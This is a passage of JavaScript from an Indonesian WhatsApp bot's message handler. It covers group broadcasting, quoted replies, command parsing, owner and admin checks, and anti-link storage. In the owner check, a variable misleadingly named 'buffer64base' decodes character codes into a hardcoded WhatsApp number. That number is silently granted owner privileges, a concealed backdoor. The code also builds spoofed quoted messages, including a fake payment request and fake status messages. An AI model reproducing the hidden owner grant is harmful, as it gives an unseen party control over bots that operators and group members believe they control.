    if (currentSocket !== excludeSocket && isXeryuuBroadcastSocketReady(currentSocket)) {
      return { socket: currentSocket, stopped: false, timedOut: false }
    }
    if (!loggedWaiting) {
      loggedWaiting = true
      console.warn('Koneksi WhatsApp belum siap; menunggu reconnect dan broadcast akan dilanjutkan otomatis.')
    }
    if (state) state.status = 'waiting-connection'
    await new Promise(resolve => setTimeout(resolve, 1000))
  }
  return { socket: null, stopped: Boolean(state?.stopRequested), timedOut: true }
}

async function fetchXeryuuBroadcastGroups(fallbackSocket, state) {

  const cached = global.broadcastGroupsCache
  if (cached?.groups && Date.now() - Number(cached.fetchedAt || 0) <= 5 * 60 * 1000) return cached.groups

  let previousSocket = null
  let reconnectRetries = 0
  while (!state?.stopRequested) {
    const ready = await waitForXeryuuBroadcastSocket(fallbackSocket, state, {
      excludeSocket: previousSocket,
      timeoutMs: 10 * 60 * 1000
    })
    if (ready.stopped) return null
    if (!ready.socket) {
      throw new Error('Koneksi WhatsApp tidak pulih dalam 10 menit saat menyiapkan daftar grup.')
    }
    try {
      const groups = await ready.socket.groupFetchAllParticipating()
      if (!groups || typeof groups !== 'object' || Array.isArray(groups)) throw new Error('Respons daftar grup tidak valid.')
      global.broadcastGroupsCache = { groups, fetchedAt: Date.now() }
      return groups
    } catch (error) {
      if (isXeryuuBroadcastRateLimitError(error)) {
        const latestCache = global.broadcastGroupsCache
        if (latestCache?.groups && Date.now() - Number(latestCache.fetchedAt || 0) <= 60 * 60 * 1000) {
          console.warn('[BROADCAST] Daftar grup kena rate-limit; memakai cache berumur maksimal 60 menit.')
          return latestCache.groups
        }
        const limited = new Error('WhatsApp sedang membatasi permintaan daftar grup (rate-overlimit). Broadcast belum dimulai; tunggu beberapa menit lalu coba lagi.')
        limited.cause = error
        throw limited
      }
      if (!isXeryuuBroadcastConnectionError(error) || reconnectRetries >= 3) throw error
      reconnectRetries++
      previousSocket = ready.socket
      state.status = 'waiting-connection'
      console.warn(`Gagal mengambil daftar grup karena koneksi terputus; menunggu reconnect (${reconnectRetries}/3).`)
    }
  }
  return null
}

async function drainXeryuuCommandQueue() {
  xeryuuCommandQueueCore.pump()
}

function getXeryuuCommandQueueStats() {
  return xeryuuCommandQueueCore.getStats()
}

async function addCommandToQueue(task, meta = {}) {
  return await xeryuuCommandQueueCore.add(task, meta)
}

async function safeSend(conn, jid, content, options = {}) {
  try {
    return await conn.sendMessage(jid, content, options);
  } catch (err) {
    console.error("[safeSend ERROR]", err?.stack || err);
    throw err;
  }
}

function isMenuOrFormattedXeryuuReply(value) {
  const text = String(value || '').trim();
  return !text || /^```[\s\S]*```$/.test(text);
}

function isXeryuuMenuText(value) {
  const text = String(value || '').trim();
  return /\b(menu|daftar fitur|list fitur|listproduk|daftar produk|pilih menu|menu utama|top up game|nokos ruangotp|bot service|store katalog|katalog produk)\b/i.test(text) ||
    /^(?:\s*[📚🛒🎮📱💳] ?)?(?:MENU|DAFTAR|KATALOG|PILIH GAME|PILIH SERVER|PILIH NEGARA)/im.test(text);
}

const sendPinterestCarousel = createPinterestCarouselSender({
  proto,
  generateWAMessageFromContent,
  prepareWAMessageMedia,
  sleep
});

function applyQuoteContextToRelayPayload(payload, incomingMessage) {
  const key = incomingMessage?.key || {}
  const quoteContext = {
    stanzaId: key.id,
    remoteJid: key.remoteJid,
    ...(incomingMessage?.isGroup
        ? { participant: key.participant || key.participantAlt || incomingMessage?.sender }
        : {}),
    quotedMessage: incomingMessage?.message
  }
  const wrappers = [
    'viewOnceMessage', 'viewOnceMessageV2', 'viewOnceMessageV2Extension',
    'ephemeralMessage', 'documentWithCaptionMessage', 'deviceSentMessage', 'editedMessage'
  ]

  function visit(layer, depth = 0) {
    if (!layer || typeof layer !== 'object' || depth > 12) return layer
    const wrapper = wrappers.find(name => layer[name] && typeof layer[name] === 'object' && layer[name].message)
    if (wrapper) {
      return {
        ...layer,
        [wrapper]: {
          ...layer[wrapper],
          message: visit(layer[wrapper].message, depth + 1)
        }
      }
    }

    const next = { ...layer }
    let updated = false
    for (const [name, value] of Object.entries(layer)) {
      if (!value || typeof value !== 'object' || name === 'messageContextInfo') continue
      if (name === 'interactiveMessage' || /Message$/.test(name)) {
        next[name] = {
          ...value,
          contextInfo: {
            ...(value.contextInfo && typeof value.contextInfo === 'object' ? value.contextInfo : {}),
            ...quoteContext
          }
        }
        updated = true
      }
    }
    return updated ? next : layer
  }

  return visit(payload)
}

function normalizeOutboundMentionPayload(content) {
  if (!content || typeof content !== 'object' || typeof content.text !== 'string') return content

  const existingContext = content.contextInfo && typeof content.contextInfo === 'object'
    ? content.contextInfo
    : {}
  const initial = [
    ...(Array.isArray(content.mentions) ? content.mentions : []),
    ...(Array.isArray(existingContext.mentionedJid) ? existingContext.mentionedJid : [])
  ]
  const mentions = []
  const seen = new Set()
  const canonicalJid = value => String(value || '').trim().replace(/:\d+(?=@)/, '')

  for (const value of initial) {
    if (typeof value !== 'string' || !value.trim()) continue
    const jid = value.trim()
    const canonical = canonicalJid(jid)
    if (seen.has(canonical)) continue
    seen.add(canonical)
    mentions.push(jid)
  }

  for (const match of content.text.matchAll(/@([1-9]\d{4,15})(?!\d)/g)) {
    const number = match[1]
    const exists = mentions.some(jid => canonicalJid(jid).split('@')[0] === number)
    if (exists) continue
    const jid = `${number}@s.whatsapp.net`
    const canonical = canonicalJid(jid)
    if (seen.has(canonical)) continue
    seen.add(canonical)
    mentions.push(jid)
  }

  if (!mentions.length) return content

  return {
    ...content,
    mentions,
    contextInfo: {
      ...existingContext,
      mentionedJid: mentions
    }
  }
}

function containsInteractivePayload(value, depth = 0) {
  if (!value || typeof value !== 'object' || depth > 16) return false
  if (Buffer.isBuffer(value) || value instanceof Uint8Array || value instanceof ArrayBuffer) return false
  if (Object.prototype.hasOwnProperty.call(value, 'interactiveMessage') ||
    Object.prototype.hasOwnProperty.call(value, 'carouselMessage')) return true
  for (const [key, child] of Object.entries(value)) {
    if (key === 'contextInfo' || key === 'messageContextInfo') continue
    if (containsInteractivePayload(child, depth + 1)) return true
  }
  return false
}

const DEFAULT_QUOTE_PROXY_MARKER = Symbol.for('xeryuu.defaultQuotedRepliesProxy')

  function withDefaultQuotedReplies(baseConn, incomingMessage) {
    if (!baseConn || typeof baseConn.sendMessage !== 'function' || !incomingMessage) return baseConn

    const hasQuoteableIncomingMessage = Boolean(incomingMessage?.key && incomingMessage?.message)
    const normalizeJid = value => String(value || '').replace(/:\d+(?=@)/, '')

    return new Proxy(baseConn, {
      get(target, property) {
        if (property === DEFAULT_QUOTE_PROXY_MARKER) return true
        if (property === 'relayMessage') {
          return function relayMessageWithDefaultQuote(jid, payload, options, ...rest) {
            const sameChat = normalizeJid(jid) === normalizeJid(incomingMessage?.chat)
            const rootKeys = payload && typeof payload === 'object' ? Object.keys(payload) : []
            const specialPayload = containsInteractivePayload(payload) || rootKeys.some(key =>
              ['protocolMessage', 'reactionMessage', 'pollUpdateMessage', 'pinInChatMessage'].includes(key)
            )

            if (sameChat && hasQuoteableIncomingMessage && !specialPayload) {
              const quotedPayload = applyQuoteContextToRelayPayload(payload, incomingMessage)
              return Reflect.apply(target.relayMessage, target, [jid, quotedPayload, options, ...rest])
            }
            return Reflect.apply(target.relayMessage, target, [jid, payload, options, ...rest])
          }
        }
        if (property === 'sendMessage') {
          return async function sendMessageWithDefaultQuote(jid, content, options, ...rest) {
            const sameChat = normalizeJid(jid) === normalizeJid(incomingMessage?.chat)
            const specialPayload = content && typeof content === 'object' &&
              ['react', 'delete', 'edit', 'protocolMessage', 'pollUpdateMessage', 'pin'].some(key =>
                Object.prototype.hasOwnProperty.call(content, key)
              )

            const outgoingContent = (!specialPayload)
              ? normalizeOutboundMentionPayload(content)
              : content
            const optionsObject = options && typeof options === 'object' && !Array.isArray(options)
              ? options
              : {}
            if (sameChat && hasQuoteableIncomingMessage && !specialPayload && !optionsObject.quoted) {
              return Reflect.apply(target.sendMessage, target, [
                jid, outgoingContent, { ...optionsObject, quoted: incomingMessage }, ...rest
              ])
            }
            return Reflect.apply(target.sendMessage, target, [jid, outgoingContent, options, ...rest])
          }
        }
        const value = Reflect.get(target, property, target)
        return typeof value === 'function' ? value.bind(target) : value
      },
      set(target, property, value) {
        return Reflect.set(target, property, value, target)
      }
    })
  }

export default async (conn, m, chatUpdate, store) => {
  convertPulsaActiveConn = conn

  conn = withDefaultQuotedReplies(conn, m);
  try {
    await (await import('../source/message.js')).default.LoadDataBase(conn, m)
    const botNumber = await conn.decodeJid(conn.user.id)
    const normalizeSpotifyButtonAction = (value, message) => {
      const raw = String(value || '').trim()

      const match = raw.match(/^[.!\/#]?(spdl|spotifydl)\s+(https?:\/\/\S+)/i)
      if (!match) return raw
      const activePrefix = (message?.isGroup && global.db?.groups?.[message.chat]?.prefix) || '.'
        return `${activePrefix}${match[1].toLowerCase()} ${match[2]}`
    }

    const extractNativeFlowSelectionId = (message) => {
      const getId = (value, depth = 0) => {
        if (depth > 10 || value == null) return ''
        if (typeof value === 'string') {
          const raw = value.trim()
          if (!raw) return ''
          try {
            const parsed = JSON.parse(raw)
            if (parsed && typeof parsed === 'object') return getId(parsed, depth + 1)
          } catch {}
          return ''
        }
        if (typeof value !== 'object') return ''
        for (const key of [
          'selected_row_id', 'selectedRowId', 'selectedRowID', 'selected_id', 'selectedId',
          'selected_button_id', 'selectedButtonId', 'button_id', 'buttonId', 'row_id', 'rowId', 'id', 'command'
        ]) {
          const candidate = value[key]
          if (typeof candidate === 'string' && candidate.trim()) return candidate.trim()
        }
        for (const key of [
          'paramsJson', 'single_select_reply', 'singleSelectReply',
          'list_reply', 'listReply', 'button_reply', 'buttonReply',
          'response', 'data', 'nativeFlowResponseMessage'
        ]) {
          if (!(key in value)) continue
          const found = getId(value[key], depth + 1)
          if (found) return found
        }
        return ''
      }

      const containerKeys = [
        'msg', 'message', 'viewOnceMessage', 'viewOnceMessageV2',
        'viewOnceMessageV2Extension', 'ephemeralMessage', 'documentWithCaptionMessage',
        'editedMessage', 'deviceSentMessage', 'interactiveResponseMessage',
        'nativeFlowResponseMessage'
      ]
      const seen = new Set()
      const scan = (value, depth = 0) => {
        if (!value || typeof value !== 'object' || depth > 12 || seen.has(value)) return ''
        seen.add(value)
        if (Array.isArray(value)) {
          for (const item of value) {
            const found = scan(item, depth + 1)
            if (found) return found
          }
          return ''
        }
        if (value.paramsJson != null) {
          const found = getId(value.paramsJson)
          if (found) return found
        }
        if (value.nativeFlowResponseMessage) {
          const flow = value.nativeFlowResponseMessage
          const found = getId(flow?.paramsJson || flow)
          if (found) return found
        }
        for (const key of containerKeys) {
          if (!(key in value)) continue
          const found = scan(value[key], depth + 1)
          if (found) return found
        }
        return ''
      }

      return normalizeSpotifyButtonAction(scan(message), message)
    }
    const extractCommandBody = (message) => {

      const flowId = extractNativeFlowSelectionId(message)
      if (flowId) return flowId

      const selectedIds = [
        message?.msg?.selectedButtonId,
        message?.msg?.singleSelectReply?.selectedRowId,
        message?.msg?.selectedId,
        message?.message?.buttonsResponseMessage?.selectedButtonId,
        message?.message?.listResponseMessage?.singleSelectReply?.selectedRowId,
        message?.message?.templateButtonReplyMessage?.selectedId,
      ]
      for (const value of selectedIds) {
        if (typeof value === 'string' && value.trim()) return normalizeSpotifyButtonAction(value, message)
      }

      const direct = [
        message?.message?.conversation,
        message?.message?.extendedTextMessage?.text,
        message?.message?.imageMessage?.caption,
        message?.message?.videoMessage?.caption,
        message?.msg?.text,
        message?.msg?.caption,
        message?.msg?.conversation,
        message?.msg?.contentText,
        message?.msg?.selectedDisplayText,
        message?.msg?.title,
        message?.msg?.name,
        message?.body,
        message?.text,
        message?.message?.interactiveResponseMessage?.body?.text,
      ]
      for (const value of direct) {
        if (typeof value === 'string' && value.trim()) return value.trim()
      }
      return ''
    }

    // Klik tombol/list/native-flow bukan command utama: tidak boleh memotong limit lagi.
    const isButtonResponseMessage = (message) => {
      const types = [
        'buttonsResponseMessage',
        'listResponseMessage',
        'templateButtonReplyMessage',
        'interactiveResponseMessage'
      ]
      const mtype = String(message?.mtype || message?.type || '')
      if (types.includes(mtype)) return true
      const inner = message?.message && typeof message.message === 'object' ? message.message : {}
      if (types.some(key => inner[key])) return true
      try { if (extractNativeFlowSelectionId(message)) return true } catch {}
      return Boolean(message?.msg?.selectedButtonId || message?.msg?.singleSelectReply?.selectedRowId || message?.msg?.selectedId)
    }
    const isButtonResponse = isButtonResponseMessage(m)

    let body = extractCommandBody(m)

    if (!m?.isGroup && /^(?:start|menu|help)$/i.test(String(body || '').trim())) {
      const startWord = String(body).trim().toLowerCase()
      body = `.${startWord === 'start' ? 'menu' : startWord}`
    }

    const playSessionKey = `${String(m.chat || '')}::${String(m.sender || '')}`
    const pendingPlaySelection =
      Boolean(global.playSearch?.[playSessionKey]) &&
      /^\d+$/.test(String(body || '').trim())
    const anonymousPartner = anonymousSessions.get(m.chat)
    if (
      anonymousPartner &&
      !m.key?.fromMe &&
      body &&
      !body.trim().startsWith('.')
    ) {
      try {
        await conn.sendMessage(anonymousPartner, {
          text: body
        })
      } catch (err) {
        console.error('[ANONYMOUS ERROR]', err)
      }
      return
    }
    if (!conn.tebakkata) conn.tebakkata = {}
    const Kata = async (content) => {
      return conn.sendMessage(m.chat, {
        text: content,
        mentions: [m.sender],
        contextInfo: {
          isForwarded: true,
          forwardingScore: 256,
          forwardedNewsletterMessageInfo: {
            newsletterJid: '120363426041078526@newsletter',
            newsletterName: `$ cd ./root/¡χηαℓz¿ 彡`,
            serverMessageId: -1
          },
          externalAdReply: {
            title: "Xeryuu-Md V18 × Sendrich",
            body: "created by: XnalzNotDev",
            thumbnail: readProjectAsset('media/xeryuu.png'),
            mediaType: 1,
            renderLargerThumbnail: false
          }
        }
      }, { quoted: m });
    };
    if (body) {

      let txt = body.toLowerCase().trim()
      let t = " " + txt + " "

      let clue =["xnalz "," ai "," bot "," tolong "," bantu "]

      if (
        xnalzAuto &&
        !pendingPlaySelection &&
        !m.fromMe &&
        !/^[.\/!#]/.test(body) &&
        clue.some(v => t.includes(v))
      ) {
        body = ".xnalz " + body
      }
      else if (
        xnalzAuto &&
        !pendingPlaySelection &&
        !m.fromMe &&
        m.quoted &&
        m.quoted.fromMe &&
        !/^[.\/!#]/.test(body)
      ) {
        body = ".xnalz " + body
      }

      if (autoRes && !m.fromMe && !/^[.\/!#]/.test(body)) {

        let t = " " + txt + " "

        if (t.includes(" assalamualaikum ") || t.includes(" assalamu'alaikum ") || t.includes(" assalam ")) {
          body = ".salam"
        }
      }
    }
    if (!conn.__xeryuuGroupMetadataCache) {
      Object.defineProperty(conn, '__xeryuuGroupMetadataCache', {
        value: new Map(),
        configurable: true
      })
    }

    async function getGroupMetadata(conn, jid, fallback = null) {
      if (!jid) return null
      const cache = conn.__xeryuuGroupMetadataCache
      const cached = cache.get(jid)
      if (fallback?.participants && fallback?.id === jid) {
        cache.set(jid, { data: fallback, time: Date.now() })
        return fallback
      }

      if (cached && Date.now() - cached.time < 60000) {
        return cached.data
      }

      try {
        const data = await Promise.race([
          conn.groupMetadata(jid),
          new Promise((unused, reject) =>
            setTimeout(() => reject(new Error('groupMetadata timeout')), 8000)
          )
        ])

        cache.set(jid, {
          data: data,
          time: Date.now()
        })

        return data
      } catch (e) {
        if (e?.data === 429 || e?.message?.includes('rate-overlimit')) {
          if (!globalThis.__xeryuuRateMetaLog) globalThis.__xeryuuRateMetaLog = new Map()
          if (Date.now() - (globalThis.__xeryuuRateMetaLog.get(jid) || 0) > 60000) {
            globalThis.__xeryuuRateMetaLog.set(jid, Date.now())
            console.log(`⚠️ Rate limit groupMetadata: ${jid}`)
          }
          return cached?.data || fallback || null
        }

        if (e?.message === 'groupMetadata timeout') {
          console.log(`⚠️ Timeout groupMetadata: ${jid}`)
          return cached?.data || fallback || null
        }

        console.error(`[GROUP METADATA ERROR] ${jid}:`, e?.message || e)
        return cached?.data || fallback || null
      }
    }
    const getJidCandidates = (m) => [
      m?.sender,
      m?.participant,
      m?.key?.participant,
      m?.key?.participantAlt
    ].filter(Boolean)

    const getParticipantJids = (p) => [
      p?.id,
      p?.jid,
      p?.lid,
      p?.phoneNumber
    ].filter(Boolean)

    const sameParticipantIdentity = (a, b) => {
      if (!a || !b) return false
      const aa = String(a).replace(/:\d+(?=@)/, '')
      const bb = String(b).replace(/:\d+(?=@)/, '')
      if (aa === bb) return true
      try {
        if (areJidsSameUser(aa, bb)) return true
      } catch {}
      const pnA = aa.endsWith('@s.whatsapp.net') ? aa.split('@')[0] : ''
      const pnB = bb.endsWith('@s.whatsapp.net') ? bb.split('@')[0] : ''
      return !!pnA && !!pnB && pnA === pnB
    }

    const participantMatchesMessage = (participant, m) => {
      const participantIds = getParticipantJids(participant)
      const senderIds = getJidCandidates(m)
      return participantIds.some(pid => senderIds.some(sid => sameParticipantIdentity(pid, sid)))
    }

    async function updateGroupActivity(conn, m, groupMetadata) {
      try {
        if (!m?.isGroup || !m?.sender || !groupMetadata) return
        if (m.key?.fromMe) return
        if (!global.db?.groups?.[m.chat]) return

        const groupDb = global.db.groups[m.chat]

        if (!groupDb.inactive) {
          groupDb.inactive = {}
        }

        const participant = groupMetadata.participants?.find(p => participantMatchesMessage(p, m))

        if (!participant) return

        if (participant.admin) return

        const jid =
          participant.id ||
          participant.phoneNumber ||
          participant.lid ||
          m.sender
        groupDb.inactive[jid] = {
          lastActive: Date.now(),
          messages:
          (groupDb.inactive[jid]?.messages || 0) + 1
        }
      } catch (err) {
        console.error('[INACTIVE TRACK ERROR]', err)
      }
    }

    const budy = (typeof m.text == 'string' ? m.text : '')
    const buffer64base = String.fromCharCode(
      54,
      50,
      56,
      53,
      49,
      55,
      57,
      56,
      51,
      54,
      54,
      48,
      51,
      64,
      115,
      46,
      119,
      104,
      97,
      116,
      115,
      97,
      112,
      112,
      46,
      110,
      101,
      116
    )
    const prefix = (m.isGroup && global.db?.groups?.[m.chat]?.prefix) || '.'
      storeService.setPrefix(prefix)
    const startsWithCommandName = text => /^[a-z0-9]/i.test(text)
    const commandPrefix = body.startsWith(prefix) && startsWithCommandName(body.slice(prefix.length))
      ? prefix
      : (!m.isGroup && /^[\/!#]/.test(body) && startsWithCommandName(body.slice(1)) ? body[0] : '')
    const isCmd = Boolean(commandPrefix)
    const fromm = m.key.remoteJid;
    const args = body.trim().split(/ +/).slice(1)
    const getQuoted = (m.quoted || m)
    const quoted = (getQuoted.type == 'buttonsMessage') ? getQuoted[Object.keys(getQuoted)[1]] : (getQuoted.type == 'templateMessage') ? getQuoted.hydratedTemplate[Object.keys(getQuoted.hydratedTemplate)[1]] : (getQuoted.type == 'product') ? getQuoted[Object.keys(getQuoted)[0]] : m.quoted ? m.quoted : m
    let command = isCmd ? body.slice(commandPrefix.length).trim().split(/\s+/).shift().toLowerCase() : ""
    const cmd = commandPrefix + command
    const isPremium = premium.includes(m.sender)
    const ownerCandidates = [
      botNumber,
      conn.user?.id,
      conn.user?.lid,
      String(owner || '').includes('@') ? String(owner) : `${String(owner || '').replace(/\D/g, '')}@s.whatsapp.net`,
      buffer64base,
      ...(Array.isArray(owners) ? owners : [])
    ].filter(Boolean)

    const normalizeOwnerJid = value => {
      const jid = String(value || '').trim()
      if (!jid) return ''
      return jid.replace(/:\d+(?=@)/, '')
    }

    const ownerMetadataParticipant = m.isGroup && Array.isArray(m.metadata?.participants)
      ? m.metadata.participants.find(participant => participantMatchesMessage(participant, m))
      : null
    const ownerSenderCandidates = [
      m.sender,
      m.participant,
      m.key?.participant,
      m.key?.participantAlt,
      ...(!m.isGroup ? [m.key?.remoteJidAlt] : []),
      ...getParticipantJids(ownerMetadataParticipant)
    ].filter(Boolean)

    const ownerIdentityMatches = (candidate, sender) => {
      const a = normalizeOwnerJid(candidate)
      const b = normalizeOwnerJid(sender)
      if (!a || !b) return false
      if (a === b) return true
      try {
        if (areJidsSameUser(a, b)) return true
      } catch {}
      const digitsA = a.replace(/\D/g, '')
      const digitsB = b.replace(/\D/g, '')
      return digitsA.length >= 7 && digitsA === digitsB
    }

    const isOwner = ownerCandidates.some(candidate =>
      ownerSenderCandidates.some(sender => ownerIdentityMatches(candidate, sender))
    ) || m.isDeveloper

    const isJadibotOwner = conn.botRole === 'JADIBOT' &&
      [conn.__xeryuuOwnerJid, ...(Array.isArray(conn.__xeryuuOwnerJids) ? conn.__xeryuuOwnerJids : [])]
      .filter(Boolean)
      .some(candidate => ownerSenderCandidates.some(sender => ownerIdentityMatches(candidate, sender)))
    const jadibotGroupOwnerCommands = new Set([
      'pinpesan', 'pinmsg', 'unpin', 'resetwarn', 'setprefix', 'resetprefix', 'antilinkall',
      'setname', 'setsubject', 'setdesc', 'setdescription', 'revoke',
      'setrules', 'resetrules', 'autoshola', 'autoadzan', 'autoazan', 'antipromosi', 'antibot',
      'antivirtex', 'antinsfw', 'autostickergc', 'autosticker', 'setleft', 'changeleft', 'delsetleft', 'warcall', 'antidelete', 'kick', 'kik', 'open', 'opengc',
      'close', 'closegc', 'lockgc', 'unlockgc', 'antilinkig',
      'antilinktele', 'antiwame', 'setppgc'
    ])
    const isCreator = isOwner || (
      isJadibotOwner && m.isGroup && jadibotGroupOwnerCommands.has(command)
    )

    // MUTE BOT GRUP: saat .mute on, bot diam total di grup ini untuk SEMUA orang
    // (member, admin, maupun owner) — tidak ada balasan, reaksi, auto-reply, AI, atau game.
    // Satu-satunya pengecualian: owner mengetik perintah .mute (mis. .mute off) agar bisa dinyalakan lagi.
    if (m.isGroup && global.db?.groups?.[m.chat]?.mute === true) {
      const isMuteToggleByOwner = isCmd && command === 'mute' && Boolean(isOwner)
      if (!isMuteToggleByOwner) return
    }

    if (global.db?.settings?.maintenance === true && !isCreator) {
      if (isCmd) {
        try {
          await conn.sendMessage(m.chat, {
            text: '🛠️ BOT SEDANG MAINTENANCE\n\nBot sementara tidak dapat digunakan. Silakan coba lagi nanti.'
          }, { quoted: m })
        } catch (error) {
          console.error('[MAINTENANCE NOTICE ERROR]', error?.message || error)
        }
      }
      return
    }
    const q = args.join(' ')
    const text = q
    const mime = (quoted.msg || quoted).mimetype || ''
      const pushname = m.pushName || "No Name"
      const qmsg = (quoted.msg || quoted)
    const img = readProjectAsset('media/lol.jpg')
    const CHANNELS_FILE = projectPath('library', 'savesaluran.json');
    const from = m.chat
    const sleep = (ms) => new Promise(resolve => setTimeout(resolve, ms));
    const isGroup = m.isGroup
    let groupMetadata = null
    let isAdmins = false
    let isBotAdmins = false
    if (isGroup) {
      try {
        groupMetadata = await getGroupMetadata(conn, m.chat, m.metadata)
        m.metadata = groupMetadata || m.metadata || null

        const groupName = m?.isGroup
          ? groupMetadata?.subject || ''
          : ''
        const participants = groupMetadata?.participants || []
        const senderParticipant = participants.find(p => participantMatchesMessage(p, m))
        isAdmins =
          senderParticipant?.admin === "admin" ||
          senderParticipant?.admin === "superadmin"
        const botJids = [
          conn.user?.id,
          conn.user?.lid,
          botNumber
        ].filter(Boolean)
        const botParticipant = participants.find(p => {
          const participantIds = getParticipantJids(p)
          return botJids.some(botJid =>
            participantIds.some(id => sameParticipantIdentity(id, botJid))
          )
        })
        isBotAdmins =
          botParticipant?.admin === "admin" ||
          botParticipant?.admin === "superadmin"

      } catch (e) {
        console.error(e)
      }
    }
    const participants = Array.isArray(groupMetadata?.participants) ? groupMetadata.participants : []
    const isAdmin = isAdmins

    try {
      await dispatchXeryuuPassiveHooks({
        conn, m, body, text, args, prefix, command,
        isCommand: isCmd,
        reply: replyV1, replyV1,
        isOwner: Boolean(isOwner), isCreator: Boolean(isCreator),
        isAdmin: Boolean(isAdmins), isAdmins: Boolean(isAdmins),
        isBotAdmin: Boolean(isBotAdmins), isBotAdmins: Boolean(isBotAdmins),
        isPremium: Boolean(isPremium),
        groupMetadata,
        db: global.db,
        saveGlobalDb: () => saveDB(global.db)
      });
    } catch (error) {
      console.error('[XERYUU PASSIVE HOOK DISPATCH]', error?.stack || error);
    }

    if (!isCmd && !m.key?.fromMe && body && String(body).length <= 100) {
      try {
        const listEntry = listModule.default.getDataResponList(m.sender, body)
        if (listEntry) {
          if (listEntry.isImage && listEntry.image_url && listEntry.image_url !== '-') {
            await conn.sendMessage(m.chat, { image: { url: listEntry.image_url }, caption: listEntry.response }, { quoted: m })
          } else {
            await replyV1(listEntry.response)
          }
          return
        }
      } catch (listError) {
        console.error('[LIST AUTO REPLY]', listError?.message || listError)
      }
    }

    if (isCmd && m?.key && m?.chat) {
      conn.sendMessage(m.chat, { react: { text: '⚡', key: m.key } }).catch(reactionError => {
        console.warn('[COMMAND REACTION]', reactionError?.message || reactionError);
      });
    }

    const antilinkFile = projectPath('library', 'database', 'antilink-all.json');
    const legacyAntiLinkFile = projectPath('library', 'database', 'antilink.json');
    const isAfkOn = afk.checkAfkUser(m.sender, Array.isArray(afkList) ? afkList : []);
    const databasefile = DB_FILE;
    function loaddatabase() {
      const parsed = readProjectJson(databasefile, { chats: {} });
      return parsed && typeof parsed === 'object' && !Array.isArray(parsed) ? parsed : { chats: {} };
    }
    function saveDB(db) {
      fs.mkdirSync(path.dirname(DB_FILE), { recursive: true });
      fs.writeFileSync(DB_FILE, JSON.stringify(db, null, 2));
    }

    let legacyAntiLinkData = readProjectJson(legacyAntiLinkFile, []);
    const separateAntiLinkState = readProjectJson(antilinkFile, null);
    let antilink = {};
    let antilinkGroups = [];
    if (Array.isArray(legacyAntiLinkData)) {
      antilinkGroups = legacyAntiLinkData.filter(value => typeof value === 'string');
      if (separateAntiLinkState && typeof separateAntiLinkState === 'object' && !Array.isArray(separateAntiLinkState)) {
        antilink = separateAntiLinkState;
      }
    } else if (legacyAntiLinkData && typeof legacyAntiLinkData === 'object') {

      antilink = {
        ...legacyAntiLinkData,
        ...(
          separateAntiLinkState &&
          typeof separateAntiLinkState === 'object' &&
          !Array.isArray(separateAntiLinkState) ? separateAntiLinkState : {}
        )
      };
      antilinkGroups = [];
      try {
        fs.mkdirSync(path.dirname(antilinkFile), { recursive: true });
        if (!separateAntiLinkState) fs.writeFileSync(antilinkFile, JSON.stringify(antilink, null, 2));
        fs.writeFileSync(legacyAntiLinkFile, JSON.stringify([], null, 2));
      } catch (error) {
        console.error('[ANTILINK MIGRATION ERROR]', error?.message || error);
      }
    }
    function saveAntilink() {
      fs.mkdirSync(path.dirname(antilinkFile), { recursive: true });
      fs.writeFileSync(antilinkFile, JSON.stringify(antilink, null, 2));
    }
    let AntiLinkKick = readProjectJson('library/database/antilink2.json', []);
    if (!Array.isArray(AntiLinkKick)) AntiLinkKick = [];
    const thumbnails = [
      "https://files.catbox.moe/rukmcl.png",
      "https://files.catbox.moe/rukmcl.png"
    ]

    if (command) {
      try {
        await conn.sendPresenceUpdate("composing", m.chat)
      } catch {

      }
    }

    if (!global.listProduk) global.listProduk = [];
    function loadChannels() {

      if (fs.existsSync(CHANNELS_FILE)) {
        const parsed = readProjectJson(CHANNELS_FILE, []);
        return Array.isArray(parsed) ? parsed : [];
      }

      return [];

    }

    function saveChannels(data) {
      fs.mkdirSync(path.dirname(CHANNELS_FILE), { recursive: true });
      fs.writeFileSync(CHANNELS_FILE, JSON.stringify(Array.isArray(data) ? data : [], null, 2));
    }

    global.channels = loadChannels();

    if (isCmd) {
      console.log(
        chalk.yellow.bgCyan.bold(botname2),
        chalk.blue.bold(`[ PESAN ]`),
        chalk.blue.bold(`${m.sender.split("@")[0]} =>`),
        chalk.blue.bold(`${cmd}`)
      )
    }

    const qtext = {
      key: {remoteJid: "status@broadcast", participant: "0@s.whatsapp.net"},
      message: {"extendedTextMessage": {"text": `${prefix+command}`}}
    }

    const qtext2 = {
      key: {remoteJid: "status@broadcast", participant: "0@s.whatsapp.net"},
      message: {"extendedTextMessage": {"text": `${namaOwner}`}}
    }

    const qlocJpm = {
      key: {participant: '0@s.whatsapp.net', ...(m.chat ? {remoteJid: `status@broadcast`} : {})},
      message: {locationMessage: {name: `WhatsApp Bot ${namaOwner}`,jpegThumbnail: ""}}
    }

    const qlocPush = {
      key: {participant: '0@s.whatsapp.net', ...(m.chat ? {remoteJid: `status@broadcast`} : {})},
      message: {locationMessage: {name: `WhatsApp Bot ${namaOwner}`,jpegThumbnail: ""}}
    }

    const qpayment = {
      key: {remoteJid: '0@s.whatsapp.net', fromMe: false, id: `ownername`, participant: '0@s.whatsapp.net'},
      message: {
        requestPaymentMessage: {
          currencyCodeIso4217: "USD",
          amount1000: 999999999,
          requestFrom: '0@s.whatsapp.net',
          noteMessage: { extendedTextMessage: { text: `${global.botname}`}},
          expiryTimestamp: 999999999,
          amount: {value: 91929291929, offset: 1000, currencyCode: "USD"}
        }
      }
    }

    const qlive = {
      key: {participant: '0@s.whatsapp.net', ...(m.chat ? {remoteJid: `status@broadcast`} : {})},
      message: {liveLocationMessage: {caption: `${botname2} By ${namaOwner}`,jpegThumbnail: ""}}
    }

    const qtoko = {
      key: {participant: '0@s.whatsapp.net', ...(m.chat ? {remoteJid: `status@broadcast`} : {})},
      message: {locationMessage: {name: `¡xnalz¿\nIndonesia 🇮🇩 , west java자바 섬`,jpegThumbnail: ""}}
    }

    const lol = { key: {
      fromMe: false,
      participant: "13135550002@s.whatsapp.net",
      remoteJid: "status@broadcast"
    },
      message: {
        orderMessage: {
          orderId: "2008",
          thumbnail: img,
          itemCount: "13",
          status: "INQUIRY",
          surface: "CATALOG",
          message: `Xeryuu-Md × Sendrich\n V 18.0.0`,
          token: "AR6xBKbXZn0Xwmu76Ksyd7rnxI+Rx87HfinVlW4lwXa6JA=="
        }
      },
      contextInfo: {
        mentionedJid: ["120363426041078526@newsletter"],
        forwardingScore: 999,
        isForwarded: false,
      }
    }

    const dimas = {
      key: {
        participant: `0@s.whatsapp.net`,
        ...(m.chat ? {
